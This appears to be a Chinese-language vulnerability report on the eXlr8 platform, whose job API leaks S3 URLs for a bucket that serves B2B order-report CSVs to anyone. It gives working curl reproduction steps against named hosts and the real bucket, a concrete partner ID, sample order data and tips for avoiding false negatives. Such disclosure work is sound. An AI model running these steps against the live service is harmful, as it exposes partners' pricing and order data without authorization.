# eXlr8 公共 S3 桶 b2bReports/DP_ORDER_REPORT/ 匿名可读（按 dpID+日期确定性 key）

## 一、一句话结论

eXlr8 平台（Go 服务 platformExlr8）的异步导出任务面 `GET /v1/jobs` 会把导出文件的**完整 S3 URL 明文回显**在该任务的 `fileURL` 字段；而这条 URL 指向的公共桶 `<env>-platform-<brand>-public.s3.ap-south-1.amazonaws.com` **允许匿名 GetObject**。因此：

- 只要有一个合法 dpID（或任一能读到 jobs 的 DP 会话），就能按 `b2bReports/DP_ORDER_REPORT/{dpID}_{yyyyMMdd}_to_{yyyyMMdd}.csv` 的**确定性 key 规则**直接下载该履约商的 B2B 订单报表 CSV；
- 真正取数的那一发请求**零 Cookie / 零 Authorization / 零签名**；
- 桶 `ListBucket` 是 403（AccessDenied），所以影响面是「按已知 dpID 定向读取」，**不是**全量导出——定级需以此为边界。

实测对象：`HTTP 200 / 46922B`，CSV 含订单号、下单时间、品牌、商品、Product ID、面额、变体、数量、Unit Price (Partner Price)、Gross Order Value、Discount/Fees、Net Payable Amount、Order Status。

## 二、与同族条目的关系（先看，别重复造轮子）

- 同桶的**素材/图片**匿名读：见「KStore CRM stage 三读接口零凭据全量枚举 … 并派生 S3 附件桶匿名读」（assets/store/products/*.png，33/33 200）。本条打的是**同一个桶的另一条业务前缀** `b2bReports/DP_ORDER_REPORT/`，内容是真实订单商务数据，而非公开可展示素材 → 影响面性质不同（数据泄露 vs 素材）。
- 同族的「S3 自定义域桶：禁列举但放开 GetObject」条目适用于其它桶（自定义域名 CNAME 形态），可作方法参照；但本条的关键增量是**确定性 key 由业务 API 的 fileURL 直接给出**，不需要猜 key。
- 前置身份获取（DP_ADMIN JWT）见 eXlr8 上游 B2B 登录弱口令条目；`/v1/jobs` 本身需要 Bearer。本条不重复这些链条。

## 三、前置条件

1. 一枚**合法 dpID**（UUID 形态，如 `daa30819-8150-4490-b20f-65b75cb148ba`）。来源：
   - `/v1/jobs` 响应里的 `userId` / `email`（最直接，同一个 job 的 fileURL 已经把 dpID 写在文件名里）；
   - `/v1/stores/{store}/configs`、`/v1/orders/b2b/delivery-partners/{dpID}` 等认证读面。
2. 一枚可访问 `/v1/jobs` 的 Bearer（任意 DP 账号；本条的漏洞点不在身份获取，而在对象级存取控制）。
3. 日期窗口：`{起}_{止}` 形如 `20260401_to_20260417`（`yyyyMMdd`）。报表按自然日/区间切分，窗口取 jobs 中真实存在的那一段最稳。
4. **必须 `curl --noproxy '*'` 直连**（本机 mitmproxy 会改写响应体，是本类目标第一假阴性来源）；python 用 `requests(trust_env=False)` / `urllib ProxyHandler({})`。
5. 只读：只发 GET；**禁止** PUT / DELETE / 改 ACL / 改桶策略。

## 四、复现步骤

```bash
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
API=https://stage-platform-exlr8.exlr8now.com        # prod 同构：https://prod-platform-exlr8.exlr8now.com
BKT=https://stage-platform-exlr8-public.s3.ap-south-1.amazonaws.com
TOK='<DP_ADMIN JWT>'
```

### 步骤 0 —— 基线：确认主机有全局鉴权兜底（排除「全站放开」）

```bash
curl -sk --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$API/v1/zz-rand-$RANDOM"
# 期望 401 / ~103B {"error":"unauthenticated","errCode":"UNAUTHORIZED",...}
```

### 步骤 1 —— 从 /v1/jobs 拿确定性 key（主判据 A：URL 由业务 API 明文下发）

```bash
curl -sk --noproxy '*' -A "$UA" -H "Authorization: Bearer $TOK" \
  "$API/v1/jobs" -o jobs.json -w '%{http_code} %{size_download}\n'
# 期望 200 / ~3838B

python3 - <<'PY'
import json
d = json.load(open('jobs.json'))
for j in d.get('jobs', []):
    if j.get('jobType') == 'DP_ORDER_REPORT':
        print(j.get('jobType'), j.get('status'), j.get('userId'), j.get('email'))
        print(j.get('fileURL'))
PY
```

真实回显（节选）：

```json
{"jobs":[{"id":"6b5d116d-…","jobType":"DP_ORDER_REPORT",
 "fileURL":"https://stage-platform-exlr8-public.s3.ap-south-1.amazonaws.com/b2bReports/DP_ORDER_REPORT/daa30819-8150-4490-b20f-65b75cb148ba_20260401_to_20260417.csv",
 "userId":"daa30819-8150-4490-b20f-65b75cb148ba","email":"<redacted>","status":"COMPLETED"}]}
```

⇒ 命名规则：`b2bReports/DP_ORDER_REPORT/{dpID}_{start}_{end}.csv`，三段均来自业务对象自身，确定性可预测。

### 步骤 2 —— 零凭据直取对象（主判据 B：对象级匿名可读）

```bash
KEY="b2bReports/DP_ORDER_REPORT/daa30819-8150-4490-b20f-65b75cb148ba_20260401_to_20260417.csv"
curl -sk --noproxy '*' -A "$UA" "$BKT/$KEY" -o report.csv -D hdr.txt -w '%{http_code} %{size_download} %{content_type}\n'
# 注意：本条命令**不带**任何 Cookie / Authorization / 签名 query
# 期望 200 / 46922B / text/csv（或 application/octet-stream）

head -1 report.csv
# Order ID,Order Date with time,Brand Name,Product Name,Product ID,Denomination,Variant Name,Variant ID,Quantity,Unit Price (Partner Price),Gross Order Value,Discount / Fees,Net Payable Amount,Order Status
```

数据行样本（脱敏）：

```
ORDIN0904202699f076b,09-04-2026 10:59:38,<Brand>,<Product>,…,1000.00,<Variant>,VAR-…,1,980,980,20,980,COMPLETED
```

### 步骤 3 —— 对照：桶不可 List（定级边界，必做）

```bash
curl -sk --noproxy '*' -A "$UA" -o list.xml -w '%{http_code} %{size_download}\n' \
  "$BKT/?list-type=2&prefix=b2bReports/&max-keys=20"
# 期望 403 / 243B
# <Error><Code>AccessDenied</Code><Message>Access Denied</Message>…</Error>
```

### 步骤 4 —— 定向读取的扩大验证（可选，验证「按 dpID 定向」而非单文件巧合）

```bash
# 4a) 用第二个 dpID（来自 /v1/users/b2b 或 /v1/orders/b2b/delivery-partners）拼同一规则
KEY2="b2bReports/DP_ORDER_REPORT/<other_dpID>_20260401_to_20260417.csv"
curl -sk --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' "$BKT/$KEY2"
# 4b) 不存在/未生成的对象应回 403 或 404（NoSuchKey），据此区分「对象级放开」与「桶级开放」
curl -sk --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$BKT/b2bReports/DP_ORDER_REPORT/zz-rand-$RANDOM_20260101_to_20260102.csv"
```

## 五、判据表

| 观测 | 含义 |
|---|---|
| `/v1/zz-rand` → `401 / ~103B unauthenticated` | 主机有全局鉴权中间件，200 不是全站放开 |
| 带 Bearer `GET /v1/jobs` → `200 / ~3838B`，条目含 `jobType=DP_ORDER_REPORT` + 完整 `fileURL` | 导出任务把对象存储地址与命名规则明文下发给业务方 |
| `fileURL` 三段 = `{dpID}_{yyyyMMdd}_{yyyyMMdd}.csv` | key 确定性、可由已知 dpID + 日期预测 |
| 对该 URL **零凭据** GET → `200 / 46922B` 且首行为订单表头 | 对象级匿名 GetObject 成立（核心判据） |
| CSV 含 Partner Price / Net Payable / 订单状态 | 商业敏感字段，非公开素材 |
| 同桶 `?list-type=2&prefix=b2bReports/` → `403 AccessDenied` | 桶不可列举，影响面限于「已知 dpID 定向取」 |
| 随机 key → `403/404` | 排除「桶内所有 key 都 200」的假象 |

## 六、影响与边界（别夸大）

已证实：

- `/v1/jobs` 会把 `DP_ORDER_REPORT` 导出件的完整 S3 URL（含 dpID、起止日期）直接返回给调用方；
- 该桶对应前缀**零凭据可 GetObject**，实测下载到 46922B 的真实 B2B 订单报表，含订单号、时间、品牌/商品/变体 ID、面额、`Unit Price (Partner Price)`、`Gross Order Value`、`Discount / Fees`、`Net Payable Amount`、订单状态；
- key 三段全部可预测（dpID 从认证面/其它渠道可得，日期窗口是业务常规粒度）；
- 桶不可 List ⇒ 无法一次性拖全量，攻击者需要**先知道 dpID**。

未证实（不要写进报告）：

- 未证明可跨租户任意 dpID 全部命中（只验证了 jobs 中出现的那个 dpID 的对象）；
- 未取得任何卡号/PIN/兑换码/凭证——报表是**订单商务数据**，不是交付凭证；
- 未验证 prod 环境同前缀是否同样放开（本条为 stage 桶）；
- `ListBucket` 仍 403 ⇒ 不存在「整桶拖库」结论。

⇒ 定级 **medium**：真实价值是「他人 B2B 订单数据（含 Partner Price/净额）按 dpID 定向读取」，可作为竞争情报/商务数据泄露，但不构成获卡通道，也不是全量导出。

## 七、失败时的常见原因

1. **走了本机代理** → 响应被改写或命中原缓存，字节数/表头对不上。必须 `--noproxy '*'`。
2. **直接裸打对象而没先取 jobs** → key 拼错（日期格式是 `yyyyMMdd`，区间用 `_to_`；dpID 是完整 UUID，不要截断）。
3. **拿 prod 的 dpID 打 stage 桶（或反之）** → 对象不存在，回 403/404；环境要配对。
4. **把 403 当成「桶私有」** → 先区分是 `AccessDenied`（策略拒绝）还是 `NoSuchKey`（对象不存在）；对已知真实 key 的 200 才是判据。
5. **只测 ListBucket 就下结论** → 本类桶的典型形态恰恰是 List 403 + GetObject 200，只测 List 会漏报。
6. **导出任务未 COMPLETED** → `status` 非 `COMPLETED` 时对象可能尚未生成，先挑已完成 job。
7. **TLS 抖动 / 边缘 5xx** → 重试一次；持续失败改 `python3 http.client(verify=False)` 直连复测。

## 八、证伪条件

- 已知真实 key 的 GET 返回 `403 AccessDenied`（而不是 200）→ 对象级放开已修复；
- `/v1/jobs` 的 `fileURL` 改为预签名短时 URL 或改为需鉴权的下载网关 → 命名规则泄露链消失；
- 桶开启 Block Public Access 且 `List`/`Get` 均 403 → 本条不成立；
- CSV 首行不再是订单表头（改为空模板/仅表头）→ 数据泄露面降级为「对象存在性」。